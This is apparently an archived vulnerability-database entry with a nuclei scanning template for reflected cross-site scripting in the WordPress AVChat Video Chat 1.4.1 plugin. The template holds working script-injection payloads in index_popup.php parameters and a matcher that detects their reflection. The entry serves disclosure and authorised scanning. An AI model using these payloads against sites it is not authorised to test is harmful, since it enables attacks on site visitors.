---
title: 'avchat-video-chat-xss: WordPress AVChat Video Chat 1.4.1 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress AVChat Video Chat
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/avchat-video-chat-xss.yaml
biupoc_url: https://poc.biu.life/ti/eHKsFgVSzXvl2irJbSGuCd3JSWR-GWUkfvU_HMRegn4U3T0Lr_3KvRI8oHWEeFuifF9unduWplEdZVx9e99jJT1syjHnCKCfjeSKCdTZUIB-UjYtIKd8Eukq_-O2
references:
- https://wpscan.com/vulnerability/fce99c82-3958-4c17-88d3-6e8fa1a11e59/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/avchat-video-chat-xss.yaml
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-video-chat-multiple-cross-site-scripting-vulnerabilities-1-4-1
- https://wpscan.com/plugin/avchat-3/
- https://codevigilant.com/disclosure/wp-plugin-avchat-3-a3-cross-site-scripting-xss/
- https://www.securitylab.ru/vulnerability/449046.php
---

# avchat-video-chat-xss: WordPress AVChat Video Chat 1.4.1 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eHKsFgVSzXvl2irJbSGuCd3JSWR-GWUkfvU_HMRegn4U3T0Lr_3KvRI8oHWEeFuifF9unduWplEdZVx9e99jJT1syjHnCKCfjeSKCdTZUIB-UjYtIKd8Eukq_-O2) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress AVChat Video Chat
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress AVChat Video Chat 1.4.1 is vulnerable to reflected cross-site scripting via index_popup.php and multiple parameters.

## PoC

```yaml
id: avchat-video-chat-xss

info:
  name: WordPress AVChat Video Chat 1.4.1 - Cross-Site Scripting
  author: DhiyaneshDK
  severity: medium
  description: |
    WordPress AVChat Video Chat 1.4.1 is vulnerable to reflected cross-site scripting via index_popup.php and multiple parameters.
  reference:
    - https://codevigilant.com/disclosure/wp-plugin-avchat-3-a3-cross-site-scripting-xss/
    - https://wpscan.com/vulnerability/fce99c82-3958-4c17-88d3-6e8fa1a11e59
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 1
  tags: xss,wp,wpscan,wordpress,wp-plugin,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/avchat-3/index_popup.php?movie_param=%3C/script%3E%3Cscript%3Ealert(document.domain)%3C/script%3E&FB_appId=FB_appId%22%3E%3Cscript%3Ealert(document.domain)%3C/script%3E&"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'value="FB_appId"><script>alert(document.domain)</script>"'

      - type: word
        words:
          - 'text/html'
        part: header

      - type: status
        status:
          - 200
# digest: 4b0a004830460221008f457c43d1f42f88f4461f7defb2272636142080c5aa416b513cbf60e7245195022100823ed287d87f8548eb46ec3334596cc7eee1c52ca74b9806acfe377d2228692c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_avchat-video-chat-xss-wordpress-avchat-video-chat-1-4-1-cross-site-scripting.yaml`](../../pocs/2025/2025_avchat-video-chat-xss-wordpress-avchat-video-chat-1-4-1-cross-site-scripting.yaml)


## 参考链接

- https://wpscan.com/vulnerability/fce99c82-3958-4c17-88d3-6e8fa1a11e59/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/avchat-video-chat-xss.yaml
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-video-chat-multiple-cross-site-scripting-vulnerabilities-1-4-1
- https://wpscan.com/plugin/avchat-3/
- https://codevigilant.com/disclosure/wp-plugin-avchat-3-a3-cross-site-scripting-xss/
- https://www.securitylab.ru/vulnerability/449046.php
